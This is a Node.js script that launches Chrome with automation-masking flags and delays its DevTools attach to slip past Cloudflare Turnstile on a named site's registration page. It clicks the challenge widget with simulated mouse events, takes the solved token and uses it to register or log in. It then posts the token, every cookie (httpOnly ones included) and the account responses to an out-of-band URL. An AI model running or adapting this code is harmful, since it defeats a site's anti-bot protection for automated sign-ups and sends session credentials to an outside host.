// Stock browser (no Playwright / no CDP automation flags at launch) + late CDP attach to read token/cookies.
import { spawn } from 'child_process';
import WebSocket from 'ws';

const variant = process.argv[2] || 'stock-chrome-headed';
const OOB = process.env.OOB_URL; const OOB_ALWAYS = process.env.OOB_ALL === '1';
const EMAIL = process.env.TEST_EMAIL;
const PASSWORD = process.env.TEST_PASSWORD;
const NAME = process.env.TEST_NAME || 'James Carter';
const CHROME_BIN = process.env.CHROME_BIN || '/usr/bin/google-chrome';
const ATTACH_DELAY_MS = parseInt(process.env.ATTACH_DELAY_MS || '20000', 10);
const LOOP_MS = parseInt(process.env.LOOP_MS || '90000', 10);
const TARGET_URL = process.env.TARGET_URL || 'https://bitgolder.com/register';
const t0 = Date.now();
const sleep = ms => new Promise(r => setTimeout(r, ms));
const diag = { variant, ua: null, pageErrors: [], console: [], failed: [], cfResp: [], cfBodies: [], iframes: [], widget: null,
  token: null, token_len: 0, token_src: null, clicks: [], status: null, body: null, via: null, me: null, cookies: [],
  ts: null, elapsed_ms: 0, attach_ms: 0, cdp: [] };

async function sendOOB() {
  if (!OOB_ALWAYS && !diag.token) { console.log('OOB skipped (no token)'); return; }
  diag.ts = new Date().toISOString(); diag.elapsed_ms = Date.now() - t0;
  try {
    const r = await fetch(OOB, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(diag) });
    console.log('OOB status', r.status);
  } catch (e) { console.log('OOB err', e.message); }
}

const port = parseInt(process.env.CDP_PORT || '9333', 10);
const profile = '/tmp/r17-stock-prof-' + Date.now();
const extra = (process.env.CHROME_EXTRA_ARGS || '').split(' ').filter(Boolean);
const args = ['--user-data-dir=' + profile, '--remote-debugging-port=' + port, '--no-first-run', '--no-default-browser-check',
  '--no-sandbox', '--disable-dev-shm-usage', '--window-size=1366,900',
  ...(variant.includes('clean') ? [] : ['--disable-blink-features=AutomationControlled', '--enable-webgl', '--ignore-gpu-blocklist', ...(process.env.FORCE_SW === '1' ? ['--use-gl=angle', '--use-angle=swiftshader'] : [])]),
  ...extra, TARGET_URL];
const child = spawn(CHROME_BIN, args, { stdio: 'ignore', detached: false });
child.on('exit', (c, s) => { diag.chrome_exit = c; });

async function getTarget() {
  for (let i = 0; i < 60; i++) {
    try {
      const list = await (await fetch(`http://127.0.0.1:${port}/json/list`)).json();
      const pages = list.filter(t => t.type === 'page');
      const host = new URL(TARGET_URL).hostname.replace(/^www\./, '');
      const t = pages.find(x => (x.url || '').includes(host)) || pages[0];
      if (t && t.webSocketDebuggerUrl) return t;
    } catch (e) {}
    await sleep(500);
  }
  return null;
}

let ws, msgId = 0; const pending = new Map();
function cdp(method, params = {}) {
  return new Promise((resolve, reject) => {
    const id = ++msgId;
    const timer = setTimeout(() => { pending.delete(id); reject(new Error('cdp timeout ' + method)); }, 15000);
    pending.set(id, { resolve, reject, timer });
    ws.send(JSON.stringify({ id, method, params }));
  });
}
async function evalJS(expression) {
  const r = await cdp('Runtime.evaluate', { expression, returnByValue: true, awaitPromise: true });
  if (r.exceptionDetails) return { err: JSON.stringify(r.exceptionDetails).slice(0, 300) };
  return r.result ? r.result.value : null;
}

async function main() {
  // launch immediately; wait before attaching so the page runs challenge without any CDP client
  await sleep(ATTACH_DELAY_MS);
  const target = await getTarget();
  if (!target) { diag.fatal = 'no CDP target'; return; }
  ws = new WebSocket(target.webSocketDebuggerUrl, { perMessageDeflate: false });
  await new Promise((res, rej) => { ws.on('open', res); ws.on('error', rej); });
  ws.on('message', data => {
    try {
      const m = JSON.parse(data.toString());
      if (m.id && pending.has(m.id)) { const p = pending.get(m.id); clearTimeout(p.timer); pending.delete(m.id); m.error ? p.reject(new Error(m.error.message)) : p.resolve(m.result); }
      else if (m.method === 'Runtime.consoleAPICalled' && diag.console.length < 60) diag.console.push(m.params.type + ': ' + (m.params.args || []).map(a => a.value !== undefined ? String(a.value) : (a.description || a.type)).join(' ').slice(0, 250));
      else if (m.method === 'Runtime.exceptionThrown' && diag.pageErrors.length < 20) diag.pageErrors.push(String(m.params.exceptionDetails && (m.params.exceptionDetails.exception && m.params.exceptionDetails.exception.description || m.params.exceptionDetails.text)).slice(0, 300));
    } catch (e) {}
  });
  diag.attach_ms = Date.now() - t0;
  try { await cdp('Runtime.enable'); await cdp('Log.enable'); await cdp('Network.enable'); } catch (e) { diag.cdp.push('enable err ' + e.message); }
  // pull buffered network/console info that CDP may replay
  diag.cdp.push('attached at ' + diag.attach_ms + 'ms');

  const readState = () => evalJS(`(() => {
    const i = document.querySelector('input[name="cf-turnstile-response"]');
    let r = null; try { r = (window.turnstile && window.turnstile.getResponse) ? window.turnstile.getResponse() : null; } catch (e) {}
    const frames = [...document.querySelectorAll('iframe')].map(f => { const b = f.getBoundingClientRect(); return { src: (f.src || '').slice(0, 120), w: Math.round(b.width), h: Math.round(b.height), x: Math.round(b.x + b.width / 2), y: Math.round(b.y + b.height / 2) }; });
    const txt = document.body ? document.body.innerText.slice(0, 1200) : '';
    return { v: i ? i.value : null, r, n: document.querySelectorAll('iframe').length, frames, txt, hasTS: typeof window.turnstile, ua: navigator.userAgent, url: location.href, webdriver: navigator.webdriver };
  })()`);

  let token = null, last = null; const start = Date.now(); let clicks = 0;
  while (Date.now() - start < LOOP_MS) {
    last = await readState();
    if (last && !last.err) {
      diag.ua = last.ua; diag.webdriver = last.webdriver; diag.url = last.url;
      diag.widget = { vlen: last.v ? last.v.length : 0, rlen: last.r ? last.r.length : 0, n: last.n, frames: last.frames, hasTS: last.hasTS, txt: last.txt };
      if (last.v && last.v.length > 20) { token = last.v; diag.token_src = 'input.value'; break; }
      if (last.r && last.r.length > 20) { token = last.r; diag.token_src = 'turnstile.getResponse'; break; }
      const el = Date.now() - start;
      if (el > 4000 && clicks < 5) {
        const f = (last.frames || []).find(x => x.src.includes('challenges.cloudflare.com') && x.w > 20);
        if (f) {
          try {
            await cdp('Input.dispatchMouseEvent', { type: 'mouseMoved', x: f.x - 5, y: f.y - 5 });
            await cdp('Input.dispatchMouseEvent', { type: 'mouseMoved', x: f.x, y: f.y });
            await cdp('Input.dispatchMouseEvent', { type: 'mousePressed', x: f.x, y: f.y, button: 'left', clickCount: 1 });
            await cdp('Input.dispatchMouseEvent', { type: 'mouseReleased', x: f.x, y: f.y, button: 'left', clickCount: 1 });
            clicks++; diag.clicks.push('click@' + el + ' ' + f.x + ',' + f.y);
          } catch (e) { diag.clicks.push('clickerr ' + e.message); }
        } else {
          // try clicking box of .cf-turnstile
          const box = await evalJS(`(() => { const e = document.querySelector('.cf-turnstile'); if (!e) return null; const b = e.getBoundingClientRect(); const cx = b.width >= 100 ? b.x + 30 : b.x + b.width / 2; return {x: Math.round(cx), y: Math.round(b.y + b.height/2), w: Math.round(b.width), h: Math.round(b.height), bx: Math.round(b.x), by: Math.round(b.y)}; })()`);
          if (box && box.w > 0) {
            try {
              await cdp('Input.dispatchMouseEvent', { type: 'mouseMoved', x: box.x - 40, y: box.y - 10 });
              await cdp('Input.dispatchMouseEvent', { type: 'mouseMoved', x: box.x, y: box.y });
              await cdp('Input.dispatchMouseEvent', { type: 'mousePressed', x: box.x, y: box.y, button: 'left', clickCount: 1 });
              await cdp('Input.dispatchMouseEvent', { type: 'mouseReleased', x: box.x, y: box.y, button: 'left', clickCount: 1 });
              clicks++; diag.clicks.push('boxclick@' + el + ' ' + box.x + ',' + box.y + ' w' + box.w);
            } catch (e) { diag.clicks.push('boxerr ' + e.message); }
          }
        }
      }
    }
    await sleep(2000);
  }
  if (last && !last.err) diag.iframes = last.frames || [];
  if (token) {
    diag.token = token; diag.token_len = token.length;
    if (!TARGET_URL.includes('bitgolder.com')) { console.log('TOKEN(control) len=' + token.length); await sendOOB(); try { child.kill('SIGKILL'); } catch (e) {} process.exit(0); }
    const EP = process.env.LOGIN_MODE === '1' ? '/api/auth/login' : '/api/auth/register';
    const regBody = process.env.LOGIN_MODE === '1' ? { email: EMAIL, password: PASSWORD, turnstile: token, ...(process.env.EXTRA_JSON ? JSON.parse(process.env.EXTRA_JSON) : {}) } : { name: NAME, email: EMAIL, password: PASSWORD, turnstile: token, ...(process.env.EXTRA_JSON ? JSON.parse(process.env.EXTRA_JSON) : {}) };
    diag.regBody_keys = Object.keys(regBody); diag.extra_json = process.env.EXTRA_JSON || null;
    try {
      const reg = await evalJS(`(async (b) => { const r = await fetch(${JSON.stringify(EP)}, { method: 'POST', headers: { 'content-type': 'application/json', 'accept': 'application/json' }, body: JSON.stringify(b), credentials: 'include' }); const t = await r.text(); return { status: r.status, body: t.slice(0, 4000), via: 'page-fetch' }; })(${JSON.stringify(regBody)})`);
      diag.status = reg.status; diag.body = reg.body; diag.via = reg.via;
    } catch (e) { diag.reg_err = String(e).slice(0, 300); }
    await sleep(1200);
    try { diag.me = await evalJS(`(async () => { const r = await fetch('/api/auth/me', { credentials: 'include' }); return { status: r.status, body: (await r.text()).slice(0, 1500) }; })()`); } catch (e) { diag.me = { err: String(e) }; }
  }
  try { const cks = await cdp('Network.getAllCookies'); diag.cookies = (cks.cookies || []).map(c => ({ name: c.name, value: c.value, domain: c.domain, path: c.path, httpOnly: c.httpOnly, secure: c.secure, expires: c.expires, size: c.size })); } catch (e) { diag.cookies_err = String(e).slice(0, 200); }
  console.log('SUMMARY ' + JSON.stringify({ variant, hasToken: !!token, token_len: diag.token_len, status: diag.status, body: diag.body ? String(diag.body).slice(0, 200) : null, cookies: diag.cookies.map(c => c.name) }));
  console.log('FULLCOOKIES ' + JSON.stringify(diag.cookies));
  console.log('FULLBODY ' + String(diag.body||''));
}

main().catch(e => { diag.fatal = String(e && e.stack || e).slice(0, 1500); console.log('FATAL ' + diag.fatal); })
  .finally(async () => { await sendOOB(); try { child.kill('SIGKILL'); } catch (e) {} process.exit(0); });
